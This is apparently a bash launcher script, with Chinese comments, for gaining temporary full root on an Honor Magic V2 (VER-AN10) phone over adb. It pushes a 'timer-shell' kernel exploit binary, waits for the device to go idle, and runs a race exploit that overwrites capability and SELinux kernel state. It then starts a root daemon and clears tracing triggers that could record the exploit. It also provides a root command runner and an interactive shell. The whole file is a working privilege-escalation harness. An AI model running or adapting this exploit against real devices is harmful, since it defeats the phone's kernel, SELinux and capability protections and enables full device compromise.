#!/usr/bin/env bash
# magicv2-root.sh —— 荣耀 Magic V2（VER-AN10，10.0.0.175）用 adb 拿临时完整 root。
#
#   ./magicv2-root.sh             提权：推送文件 → 等系统空闲 → 运行 exploit → 验证
#   ./magicv2-root.sh <命令...>   已提权时，以 root 执行一条命令，例如: ./magicv2-root.sh id
#   ./magicv2-root.sh -s          交互：逐行输入命令，以 root 执行，输入 exit 结束
#   ./magicv2-root.sh -r          重启手机
#
# 绝不做的事：不写 /sys/fs/selinux/enforce，不杀挂起（parking）的 exploit 进程，不读整盘块设备。
set -u

SERIAL="${ANDROID_SERIAL:-}"
KERNEL="5.15.180-android13-8-g1c54d617912d"
MODEL="VER-AN10"
DIR="/data/local/tmp/timerroot-175"
STAGE="/data/local/tmp/ksu_stage.sh"
HERE="$(cd "$(dirname "$0")" && pwd)"
TAG="$(md5sum "$HERE/bin/timer-shell" | cut -c1-8)"
BIN="$DIR/timer-shell-$TAG"
LOG="$DIR/shell-$TAG.out"
# 每一项都是在这台机器上实测得出的，含义见 README
EXP_ENV="EXECFAIL=coredump CRASH_TRIGGER=enter KILLER=0 LOCKERS=3 PAD_FDS=3000 STAGE_TRIES=20 MAX_HIT_MS=170 SHELL_SEC=1 SHELL_CAPS=1 SHELL_SELINUX=1"
IDLE_MAX_LOAD="2.0"      # 高于此负载不开始竞争
IDLE_WAIT_SEC=1200       # 最多等多久变空闲
RUN_WAIT_SEC=720         # 一次运行最多等多久

adb_sh() { if [ -n "$SERIAL" ]; then adb -s "$SERIAL" shell "$@"; else adb shell "$@"; fi; }
dev()    { adb_sh "$@" 2>/dev/null | tr -d '\r'; }
die()    { echo "错误: $*" >&2; exit "${2:-1}"; }
usage()  { sed -n '2,8p' "$0" | sed 's/^# \{0,1\}//'; exit 0; }

CLIENT=""   # 手机上正在当 rootd 的那个二进制
root_run() {   # $1 = 要以 root 执行的命令（任意字符）
    local b64; b64="$(printf '%s' "$1" | base64 | tr -d '\n')"
    adb_sh "ROOTD_SOCK=@rootd $CLIENT rootd \"\$(echo $b64 | base64 -d)\"" 2>/dev/null | tr -d '\r'
}
rootd_alive() {   # 手机上可能有旧版本的二进制在当 rootd，逐个试
    local b
    for b in $BIN $(dev "ls $DIR/ 2>/dev/null | grep '^timer-shell' | sed 's#^#$DIR/#'"); do
        [ -n "$b" ] || continue
        if [ "$(dev "ROOTD_SOCK=@rootd $b rootd true >/dev/null 2>&1 && echo ok")" = "ok" ]; then CLIENT="$b"; return 0; fi
    done
    return 1
}

[ $# -gt 0 ] && { case "$1" in
    -h|--help) usage ;;
    -r) adb_sh reboot; echo "已发送重启命令"; exit 0 ;;
    -s) rootd_alive || die "还没有 root，先运行 $0 提权" 5
        shift; while IFS= read -r -p 'root> ' line; do [ "$line" = exit ] && break; [ -n "$line" ] && root_run "$line"; done; exit 0 ;;
    *)  rootd_alive || die "还没有 root，先运行 $0 提权" 5
        root_run "$*"; exit $? ;;
esac; }

# ---------- 提权 ----------
[ -x "$HERE/bin/timer-shell" ] || die "缺少 bin/timer-shell" 3
adb_sh true 2>/dev/null || die "没有通过 adb 连接的手机（设 ANDROID_SERIAL 指定设备）"
[ "$(adb_sh get-state 2>/dev/null | tr -d '\r')" = device ] || die "手机未授权 adb"
[ "$(dev uname -r)" = "$KERNEL" ] && [ "$(dev getprop ro.product.model)" = "$MODEL" ] \
    || die "内核/机型不匹配: $(dev getprop ro.product.model) $(dev uname -r)"

if rootd_alive; then
    echo "已经是 root："; root_run 'id; grep ^CapEff /proc/self/status; getenforce'; exit 0
fi
if [ -n "$(dev "pgrep -f $DIR/timer-shell-")" ]; then
    echo "上一次的 exploit 进程还挂着（握着失效节点，不能杀）。请先重启手机、解锁后再跑："
    echo "    $0 -r"
    exit 2
fi

echo "== 推送文件（tag=$TAG）"
adb_sh "mkdir -p $DIR && chmod 777 $DIR" >/dev/null
adb_sh "rm -f $LOG" >/dev/null
if [ -n "$SERIAL" ]; then adb -s "$SERIAL" push "$HERE/bin/timer-shell" "$BIN" >/dev/null
else adb push "$HERE/bin/timer-shell" "$BIN" >/dev/null; fi
if [ -n "$SERIAL" ]; then adb -s "$SERIAL" push "$HERE/conf/timer.conf" "$DIR/timer.conf" >/dev/null
else adb push "$HERE/conf/timer.conf" "$DIR/timer.conf" >/dev/null; fi
adb_sh "cat > $STAGE" <<EOF
#!/system/bin/sh
export ROOTD_SOCK=@rootd
exec $BIN rootd-serve
EOF
adb_sh "cat > $DIR/run-exploit.sh" <<EOF
#!/system/bin/sh
cd $DIR || exit 1
[ "\$(uname -r)" = $KERNEL ] || exit 99
setsid nohup env $EXP_ENV $BIN --conf timer.conf shell > $LOG 2>&1 < /dev/null &
EOF
adb_sh "chmod 755 $BIN $STAGE $DIR/run-exploit.sh; chmod 644 $DIR/timer.conf" >/dev/null
[ "$(dev "$BIN 2>&1 | head -1 | grep -c usage")" = 1 ] || die "手机上无法执行 $BIN" 4

echo "== 等系统空闲（负载 < $IDLE_MAX_LOAD 且没有 dex2oat 在跑；重启后要等几分钟）"
t0=$(date +%s)
while :; do
    set -- $(dev 'echo "$(cut -d" " -f1 /proc/loadavg) $(pgrep -fc dex2oat)"')
    load="${1:-9}"; dex="${2:-0}"
    if awk "BEGIN{exit !($load < $IDLE_MAX_LOAD)}" && [ "$dex" = 0 ]; then
        echo "   空闲了：load=$load"; break
    fi
    if [ $(( $(date +%s) - t0 )) -gt "$IDLE_WAIT_SEC" ]; then
        echo "   等了 $IDLE_WAIT_SEC 秒仍不空闲（load=$load dex2oat=$dex），照常尝试，成功率会低" >&2; break
    fi
    printf '\r   等待中… load=%s dex2oat=%s  ' "$load" "$dex"; sleep 20
done

echo "== 运行 exploit（4 次内核写入，通常 1–3 分钟）"
adb_sh "sh $DIR/run-exploit.sh" >/dev/null
t0=$(date +%s); result=timeout
while :; do
    out="$(dev "cat $LOG 2>/dev/null")"
    if printf '%s' "$out" | grep -q 'rootd\] listening'; then result=ok; break; fi
    if printf '%s' "$out" | grep -q 'parking without reap'; then result=parked; break; fi
    if [ "$(adb_sh get-state 2>/dev/null | tr -d '\r')" != device ]; then result=offline; break; fi
    if [ $(( $(date +%s) - t0 )) -gt "$RUN_WAIT_SEC" ]; then break; fi
    sleep 3
done
printf '%s\n' "$out" | tr -d '\000' | grep -E 'child report|securebits|cap_bset <-|selinux_state <-|selinux after|rootd\]|CapEff|^\[-\]|^\[!\]' | tail -12

case "$result" in
    ok)
        root_run 'echo 0 > /sys/kernel/tracing/tracing_on; echo 1410 > /sys/kernel/tracing/buffer_size_kb; cd /sys/kernel/tracing/events/kmem/rss_stat 2>/dev/null && for t in $(grep -v "^#" trigger 2>/dev/null); do echo "!$t" > trigger; done; true' >/dev/null
        echo "== 完成。root 状态："; root_run 'id; grep ^CapEff /proc/self/status; getenforce'
        echo "之后用: $0 <命令>   或   $0 -s"
        exit 0 ;;
    parked)
        echo "== 本次没拿到 root，exploit 进程按设计挂起（不要杀它）。"
        echo "   重启手机并解锁后再跑一次：$0 -r"; exit 2 ;;
    offline)
        echo "== 手机离线了（多半是内核重启）。开机解锁后再跑一次：$0"; exit 2 ;;
    *)
        echo "== 超时。日志在手机 $LOG；若进程仍在运行可等一会，或重启后重试。"; exit 1 ;;
esac
